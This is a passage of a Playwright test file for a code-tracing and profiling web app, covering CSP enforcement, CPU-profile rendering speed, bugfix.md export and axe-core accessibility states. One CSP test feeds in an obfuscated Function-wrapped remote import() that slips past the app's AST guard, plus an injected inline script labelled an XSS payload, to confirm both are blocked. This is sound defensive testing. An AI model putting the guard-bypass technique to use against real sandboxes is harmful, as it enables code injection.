    expect(py['content-security-policy']).not.toMatch(/(^|\s)'unsafe-eval'/); // 'wasm-unsafe-eval' (WebAssembly only) is fine
  });

  test('AC-014: the app itself triggers 0 CSP violations while loading, tracing, playing and exporting', async ({ page, context }) => {
    await context.grantPermissions(['clipboard-read', 'clipboard-write']);
    const violations: string[] = [];
    page.on('console', (m) => {
      if (/Content Security Policy|Refused to/i.test(m.text())) violations.push(m.text().slice(0, 160));
    });
    await page.addInitScript(() => {
      document.addEventListener('securitypolicyviolation', (e) => console.error(`Refused to: ${e.violatedDirective} ${e.blockedURI.slice(0, 60)}`));
    });
    await openApp(page);
    await choosePreset(page, PRESET.hunt1A);
    await runTrace(page);
    await page.locator('#play-button').click();
    await expect(page.locator('#play-button')).toBeEnabled({ timeout: 30_000 });
    await page.locator('#bugfix-button').click();
    await expect(page.getByRole('dialog', { name: 'Kiro bugfix spec' })).toBeVisible();
    await page.keyboard.press('Escape');
    expect(await pyodideState(page)).toBe('ready'); // Pyodide loads through the Python Worker CSP
    await choosePreset(page, PRESET.hunt2);
    await runTrace(page);
    expect((await summary(page)).halted).toBe(true);
    expect(violations).toEqual([]);
  });

  test('AC-014: the browser itself blocks eval on the page and an obfuscated remote import() inside the JS Worker', async ({ page }) => {
    // `localhost` is a different origin from the app's 127.0.0.1, so it is not 'self' for the Worker's script-src.
    // Without the Worker CSP this import would be fetched (and counted below); with it, the browser never asks.
    const probeUrl = 'http://localhost:4173/csp-probe.js';
    let probeHits = 0;
    await page.context().route('http://localhost:4173/**', (route) => {
      probeHits++;
      return route.fulfill({ status: 200, contentType: 'text/javascript', headers: { 'access-control-allow-origin': '*' }, body: 'export default 1;' });
    });
    await openApp(page);
    await pyodideState(page);

    // The AST guard only rejects a literal import(); Function('return import(...)') gets past it, so CSP must stop it.
    await page.locator('#code-input').fill(`Function('return import("${probeUrl}")')().catch(() => {});\n`);
    await runTrace(page);
    await page.waitForTimeout(1000);
    note('worker-import-probe-hits', String(probeHits));
    expect(probeHits, 'the JS Worker must not be able to import() a remote module').toBe(0);

    // page.evaluate() runs through the DevTools protocol, which CSP does not apply to, so test with a real page script:
    // an injected inline script (the usual XSS payload) must be refused by the page's script-src.
    const outcome = await page.evaluate(
      () =>
        new Promise<{ ran: boolean; violated: string | null }>((resolve) => {
          let violated: string | null = null;
          document.addEventListener('securitypolicyviolation', (e) => (violated = e.violatedDirective), { once: true });
          const script = document.createElement('script');
          script.textContent = 'window.__inlineRan = true;';
          document.body.append(script);
          setTimeout(() => resolve({ ran: (window as unknown as { __inlineRan?: boolean }).__inlineRan === true, violated }), 300);
        }),
    );
    note('page-inline-script', JSON.stringify(outcome));
    expect(outcome.ran).toBe(false);
    expect(outcome.violated).toMatch(/^script-src/);
  });
});

test.describe('AC-018 real profile ingestion', () => {
  test('AC-018: pasting a > 1 MB V8 .cpuprofile renders the tree in < 200 ms with the top hotspot highlighted', async ({ page }) => {
    await page.route('https://cdn.jsdelivr.net/**', (route) => route.abort()); // keep Pyodide's warm-up out of the measurement
    await openApp(page);
    const text = cpuProfileText(4000, 80_000);
    const bytes = Buffer.byteLength(text);
    note('profile-bytes', String(bytes));
    expect(bytes).toBeGreaterThan(1_000_000);
    expect(bytes).toBeLessThanOrEqual(5 * 1024 * 1024);

    // Measured in the page: paste event -> hotspot row present in the treegrid -> next frame painted.
    const renderMs = await page.evaluate(
      (profile) =>
        new Promise<number>((resolve, reject) => {
          const zone = document.querySelector('[data-testid="profile-dropzone"]')!;
          const data = new DataTransfer();
          data.setData('text/plain', profile);
          const isReady = (): boolean =>
            [...document.querySelectorAll('[role="treegrid"] [role="row"].tg-hotspot')].some((r) => (r.textContent ?? '').includes('findProduct'));
          const timer = setTimeout(() => reject(new Error('hotspot row never rendered')), 15_000);
          let t0 = 0;
          const observer = new MutationObserver(() => {
            if (!isReady()) return;
            observer.disconnect();
            requestAnimationFrame(() => {
              clearTimeout(timer);
              resolve(performance.now() - t0);
            });
          });
          observer.observe(document.body, { childList: true, subtree: true, attributes: true });
          t0 = performance.now();
          zone.dispatchEvent(new ClipboardEvent('paste', { clipboardData: data, bubbles: true, cancelable: true }));
        }),
      text,
    );
    note('profile-render-ms', renderMs.toFixed(1));
    expect(renderMs).toBeLessThan(200);

    await expect(page.getByTestId('import-status')).toContainText(`${bytes.toLocaleString('en-US')} bytes`);
    const s = await summary(page);
    expect(s.text).toContain('findProduct');
    expect(s.hotspots).toBeGreaterThan(0);
    const rows = await readRows(page);
    expect(rows.find((r) => r.frame === 'findProduct')?.hotspot).toBe(true);

    // ~3,997 siblings under (root) are folded: about 100 rows mount, not 4,000 (this is what keeps the paint fast).
    note('profile-rows-mounted', String(rows.length));
    expect(rows.length).toBeLessThanOrEqual(110);
    const fold = page.locator('[role="row"].tg-fold');
    await expect(fold).toHaveCount(1);
    await expect(fold).toHaveAttribute('aria-expanded', 'false');
    await expect(fold).toContainText(/\+ 3,[89]\d\d remaining frames/);
    expectTreegridInvariants(rows);

    // Keyboard-only: the top hotspot is reachable with Alt+ArrowDown; the fold row opens with Enter.
    await grid(page).focus();
    await page.keyboard.press('Home');
    await page.keyboard.press('Alt+ArrowDown');
    expect((await activeRow(page)).frame).toBe('findProduct');
    await page.keyboard.press('End'); // the last row is the fold row
    await expect(page.getByTestId('live-announcer')).toContainText('remaining frames. Press Enter to show them');
    expect((await activeRow(page)).id).toMatch(/^tg-row-fold:/);
    await page.keyboard.press('Enter');
    await expect(fold).toHaveCount(0);
    const opened = await readRows(page);
    expect(opened.length).toBeGreaterThan(3900);
    expect(opened.length).toBeLessThanOrEqual(5000);
    expect((await activeRow(page)).frame).toMatch(/^helper/); // focus lands on the first revealed frame
  });
});

test.describe('AC-020 Export Kiro bugfix.md', () => {
  test.beforeEach(async ({ context }) => {
    await context.grantPermissions(['clipboard-read', 'clipboard-write']);
  });

  test('AC-020: Export bugfix.md emits the 3-block Kiro spec with the observed metrics, and the downloaded file matches the preview', async ({ page }) => {
    await openApp(page);
    await choosePreset(page, PRESET.hunt1A);
    await runTrace(page);
    const summaryText = (await page.getByTestId('summary').textContent()) ?? '';
    const steps = /Traced (\d+) steps/.exec(summaryText)![1]!;

    await page.locator('#bugfix-button').click();
    await expect(page.getByRole('dialog', { name: 'Kiro bugfix spec' })).toBeVisible();
    const preview = page.getByTestId('bugfix-preview');
    const md = ((await preview.textContent()) ?? '').replace(/\r\n/g, '\n');

    const current = md.indexOf('Current Behavior (Defect)');
    const expected = md.indexOf('Expected Behavior (Correct)');
    const unchanged = md.indexOf('Unchanged Behavior (Regression Prevention)');
    const shall = md.indexOf('SHALL CONTINUE TO');
    expect(current, 'Current Behavior block').toBeGreaterThanOrEqual(0);
    expect(expected, 'Expected Behavior block').toBeGreaterThan(current);
    expect(unchanged, 'Unchanged Behavior block').toBeGreaterThan(expected);
    expect(shall, 'SHALL CONTINUE TO sits in the Unchanged block').toBeGreaterThan(unchanged);
    expect(md).toContain('priceCart');
    expect(md).toContain(`${steps} steps overall`);
    expect(md).toMatch(/line 11/);

    const downloadPromise = page.waitForEvent('download');
    await page.locator('#bugfix-download').click();
    const download = await downloadPromise;
    expect(download.suggestedFilename()).toBe('bugfix.md');
    const file = readFileSync((await download.path())!, 'utf8').replace(/\r\n/g, '\n');
    expect(file.trim()).toBe(md.trim());
    note('bugfix-md', `${md.length} chars, ${steps} steps, blocks at ${current}/${expected}/${unchanged}`);
  });
});

// ---------------------------------------------------------------------------------------------
// AC-009: axe-core across the 5 app states
// ---------------------------------------------------------------------------------------------

test.describe('AC-009 axe-core: 0 critical or serious violations in 5 states', () => {
  test('AC-009 state 1/5: initial landing', async ({ page }) => {
    await openLanding(page);
    await settleAnimations(page);
    expect(await seriousAxeViolations(page, 'landing')).toEqual([]);
  });

  test('AC-009 state 2/5: active trace with a hotspot', async ({ page }) => {
    await openApp(page);
    await choosePreset(page, PRESET.hunt1A);
    await runTrace(page);
    expect((await summary(page)).hotspots).toBeGreaterThan(0);
    await grid(page).focus();
    await page.keyboard.press('Alt+ArrowDown');
    expect((await activeRow(page)).hotspot).toBe(true);
    expect(await seriousAxeViolations(page, 'active-hotspot-trace')).toEqual([]);
  });

  test('AC-009 state 3/5: Eyes-Free Challenge Mode (B)', async ({ page }) => {
    await openApp(page);
    await choosePreset(page, PRESET.hunt1A);
    await runTrace(page);
    await grid(page).focus();
    await page.keyboard.press('b');
    await expect(page.getByTestId('eyes-free-curtain')).toBeVisible();
    expect(await seriousAxeViolations(page, 'eyes-free')).toEqual([]);
  });

  test('AC-009 state 4/5: TraceLimitExceeded', async ({ page }) => {
    await openApp(page);
    await choosePreset(page, PRESET.stressLoop);
    await runTrace(page);
    await expect(page.getByTestId('limit-banner')).toBeVisible();
    expect(await seriousAxeViolations(page, 'trace-limit-exceeded')).toEqual([]);
  });

  test('AC-009 extra: large profile with the "+ K remaining frames" fold row focused', async ({ page }) => {
    await page.route('https://cdn.jsdelivr.net/**', (route) => route.abort());
    await openApp(page);
    await page.evaluate((profile) => {
      const data = new DataTransfer();
      data.setData('text/plain', profile);
      document.querySelector('[data-testid="profile-dropzone"]')!.dispatchEvent(new ClipboardEvent('paste', { clipboardData: data, bubbles: true, cancelable: true }));
    }, cpuProfileText(4000, 80_000));
    await expect(page.locator('[role="row"].tg-fold')).toHaveCount(1);
    await grid(page).focus();
    await page.keyboard.press('End');
    expect((await activeRow(page)).id).toMatch(/^tg-row-fold:/);
    expect(await seriousAxeViolations(page, 'folded-profile-fold-row-active')).toEqual([]);
  });

  test('AC-009 state 5/5: S and M muted', async ({ page }) => {
    await openApp(page);
    await choosePreset(page, PRESET.hunt1A);
    await runTrace(page);
    await grid(page).focus();
    await page.keyboard.press('s');
    await page.keyboard.press('m');
    await expect(page.locator('#speech-toggle')).toHaveAttribute('aria-pressed', 'true');
    await expect(page.locator('#mute-toggle')).toHaveAttribute('aria-pressed', 'true');
    expect(await seriousAxeViolations(page, 'speech-on-and-muted')).toEqual([]);
  });
});
